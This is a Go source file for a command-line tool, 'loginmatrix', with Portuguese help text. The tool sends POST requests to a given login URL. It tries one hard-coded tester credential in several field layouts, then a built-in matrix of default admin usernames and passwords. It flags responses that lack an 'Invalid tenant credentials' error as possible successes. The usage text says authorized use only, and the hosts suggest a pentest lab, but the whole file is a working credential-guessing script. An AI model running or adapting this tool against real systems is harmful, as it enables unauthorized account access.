package main

import (
	"bytes"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"text/tabwriter"
	"time"
)

const (
	maxBody   = 20000
	errNeedle = "Invalid tenant credentials"
)

type attempt struct {
	Label       string
	ContentType string
	Fields      map[string]string
}

type result struct {
	Label       string `json:"label"`
	ContentType string `json:"content_type"`
	Status      int    `json:"status"`
	SetCookie   string `json:"set_cookie"`
	Location    string `json:"location"`
	ErrorString bool   `json:"error_string"`
	Verdict     string `json:"verdict"`
	Err         string `json:"error,omitempty"`
}

func buildAttempts() []attempt {
	const (
		email = "hc@pentest1.hc"
		pass  = "Cangaceiro#2026"
	)
	att := []attempt{
		{"form username+password", "form", map[string]string{"username": email, "password": pass}},
		{"form email+password", "form", map[string]string{"email": email, "password": pass}},
		{"form username+password+tenant", "form", map[string]string{"username": email, "password": pass, "tenant": "pentest1"}},
		{"form user+password", "form", map[string]string{"user": email, "password": pass}},
		{"form username=hc+password+tenant", "form", map[string]string{"username": "hc", "password": pass, "tenant": "pentest1"}},
		{"json tenant+email+password", "json", map[string]string{"tenant": "pentest1", "email": email, "password": pass}},
		{"json username+password", "json", map[string]string{"username": email, "password": pass}},
		{"json tenant+username=hc+password", "json", map[string]string{"tenant": "pentest1", "username": "hc", "password": pass}},
	}

	users := []string{
		"admin@titan.hc", "admin@admin.hc", "admin@pentest1.hc", "sre@titan.hc",
		"titan@titan.hc", "admin@default.hc", "root@titan.hc", "admin@sre.hc",
	}
	passes := []string{
		"admin", "password", "titan", "changeme",
		"sre", "Titan2026", "admin123", "titan123",
	}
	for _, u := range users {
		for _, p := range passes {
			att = append(att, attempt{
				Label:       fmt.Sprintf("default %s / %s", u, p),
				ContentType: "form",
				Fields:      map[string]string{"username": u, "password": p},
			})
		}
	}
	return att
}

func (a attempt) body() (io.Reader, string, error) {
	switch a.ContentType {
	case "json":
		b, err := json.Marshal(a.Fields)
		if err != nil {
			return nil, "", err
		}
		return bytes.NewReader(b), "application/json", nil
	default:
		v := url.Values{}
		for k, val := range a.Fields {
			v.Set(k, val)
		}
		return strings.NewReader(v.Encode()), "application/x-www-form-urlencoded", nil
	}
}

func run(client *http.Client, target string, a attempt) result {
	r := result{Label: a.Label, ContentType: a.ContentType}
	body, ct, err := a.body()
	if err != nil {
		r.Err = err.Error()
		r.Verdict = "-"
		return r
	}
	req, err := http.NewRequest(http.MethodPost, target, body)
	if err != nil {
		r.Err = err.Error()
		r.Verdict = "-"
		return r
	}
	req.Header.Set("Content-Type", ct)
	req.Header.Set("Accept", "*/*")

	resp, err := client.Do(req)
	if err != nil {
		r.Err = err.Error()
		r.Verdict = "-"
		return r
	}
	defer resp.Body.Close()

	r.Status = resp.StatusCode
	if sc := resp.Header.Get("Set-Cookie"); sc != "" {
		r.SetCookie = sc
	} else {
		r.SetCookie = "-"
	}
	if loc := resp.Header.Get("Location"); loc != "" {
		r.Location = loc
	} else {
		r.Location = "-"
	}

	data, _ := io.ReadAll(io.LimitReader(resp.Body, maxBody))
	if bytes.Contains(data, []byte(errNeedle)) {
		r.ErrorString = true
		r.Verdict = "ERR"
	} else {
		r.ErrorString = false
		r.Verdict = "OK?"
	}
	return r
}

func main() {
	var (
		target  string
		asJSON  bool
		timeout time.Duration
	)
	flag.StringVar(&target, "url", "", "URL do endpoint de login (obrigatorio), ex: http://titan.hc/login")
	flag.BoolVar(&asJSON, "json", false, "saida em NDJSON (um objeto JSON por linha)")
	flag.DurationVar(&timeout, "timeout", 10*time.Second, "timeout por requisicao")

	flag.Usage = func() {
		fmt.Fprintf(os.Stderr, "loginmatrix - testa uma matriz de tentativas de login POST (uso AUTORIZADO)\n\n")
		fmt.Fprintf(os.Stderr, "Faz uma lista embutida de POSTs (form-urlencoded e JSON) e uma matriz de\n")
		fmt.Fprintf(os.Stderr, "credenciais default. Para cada tentativa reporta status, Set-Cookie, Location\n")
		fmt.Fprintf(os.Stderr, "e se o corpo contem '%s' (ERR) ou nao (OK?). Nao segue redirects.\n\n", errNeedle)
		fmt.Fprintf(os.Stderr, "Uso:\n  loginmatrix -url <URL> [-json] [-timeout 10s]\n\n")
		fmt.Fprintf(os.Stderr, "Flags:\n")
		flag.PrintDefaults()
		fmt.Fprintf(os.Stderr, "\nExemplo:\n  loginmatrix -url http://titan.hc/login -json\n")
	}
	flag.Parse()

	if strings.TrimSpace(target) == "" {
		fmt.Fprintln(os.Stderr, "erro: -url e obrigatorio")
		flag.Usage()
		os.Exit(2)
	}
	if _, err := url.ParseRequestURI(target); err != nil {
		fmt.Fprintf(os.Stderr, "erro: -url invalida: %v\n", err)
		os.Exit(2)
	}

	client := &http.Client{
		Timeout: timeout,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	attempts := buildAttempts()

	if asJSON {
		enc := json.NewEncoder(os.Stdout)
		for _, a := range attempts {
			_ = enc.Encode(run(client, target, a))
		}
		return
	}

	w := tabwriter.NewWriter(os.Stdout, 0, 2, 2, ' ', 0)
	fmt.Fprintln(w, "LABEL\tCT\tSTATUS\tSET-COOKIE\tLOCATION\tVERDICT")
	for _, a := range attempts {
		r := run(client, target, a)
		status := fmt.Sprintf("%d", r.Status)
		if r.Err != "" {
			status = "ERR:" + r.Err
		}
		fmt.Fprintf(w, "%s\t%s\t%s\t%s\t%s\t%s\n",
			r.Label, r.ContentType, status,
			truncate(r.SetCookie, 40), truncate(r.Location, 30), r.Verdict)
	}
	w.Flush()
}

func truncate(s string, n int) string {
	if s == "" {
		return "-"
	}
	if len(s) > n {
		return s[:n-1] + "\u2026"
	}
	return s
}
